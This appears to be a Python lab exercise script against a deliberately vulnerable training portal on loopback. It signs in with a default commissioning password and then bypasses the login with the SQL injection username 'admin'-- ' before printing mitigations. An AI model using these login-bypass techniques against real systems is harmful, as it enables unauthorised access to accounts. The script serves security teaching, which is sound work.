#!/usr/bin/env python3
"""Exercise 08: the station sign-in accepts the commissioning password, and
the credential check can be rewritten from the form.

Lab exercise against your own PWNSAT-C3 Ops Portal on loopback. The portal
only exists when the station was started with PWNSAT_C3_OPS_PORTAL=1.

Two flaws share this page (backend/ops_portal/auth.py):
  * the shift account still carries the password it was commissioned with,
    and nothing counts failed attempts;
  * the credential check is built by formatting the form into SQL, so a
    quote in the username ends the literal and the rest is parsed as SQL.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import sys
import urllib.parse
import urllib.request

LAB_DEFAULT = "http://127.0.0.1:8000"


def attempt(target: str, username: str, password: str):
    """Sign in like the browser does; return the session or None."""
    jar = http.cookiejar.CookieJar()
    client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    form = urllib.parse.urlencode({"username": username, "password": password}).encode()
    with client.open(f"{target}/ops/login", form, timeout=10) as response:
        body = response.read().decode("utf-8", "replace")
    if "Sign-in failed" in body or "Station sign-in" in body:
        return None
    return client


def whoami(client, target: str) -> str:
    with client.open(f"{target}/ops", timeout=10) as response:
        body = response.read().decode("utf-8", "replace")
    marker = 'class="who">'
    start = body.find(marker)
    if start == -1:
        return "unknown"
    end = body.find("·", start + len(marker))
    return body[start + len(marker):end].strip() if end != -1 else "unknown"


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--target", default=LAB_DEFAULT)
    args = parser.parse_args()

    print("[*] 08a -- the commissioning password")
    if attempt(args.target, "operator", "wrong-password") is not None:
        print("[-] a wrong password was accepted; that is not this exercise")
        return 1
    print("    a wrong password is refused, as it should be")

    session = attempt(args.target, "operator", "pwnsat")
    if session is None:
        print("[-] operator/pwnsat refused -- has the seed been changed?")
        return 1
    print(f"[+] operator / pwnsat still works: signed in as {whoami(session, args.target)}")
    print("    no lockout either: the wrong attempt above cost nothing")

    print()
    print("[*] 08b -- the same page, rewritten from the form")
    print("    username: admin'--  (the password is never compared)")
    session = attempt(args.target, "admin'-- ", "")
    if session is None:
        print("[-] the sign-in refused it; the query may have been parameterised")
        return 1
    print(f"[+] signed in as {whoami(session, args.target)} without a password")

    print()
    print("[*] mitigation: bind the parameters, store a salted hash and compare")
    print("    in constant time, force a change of the commissioning password")
    print("    on first sign-in, and rate-limit failures.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
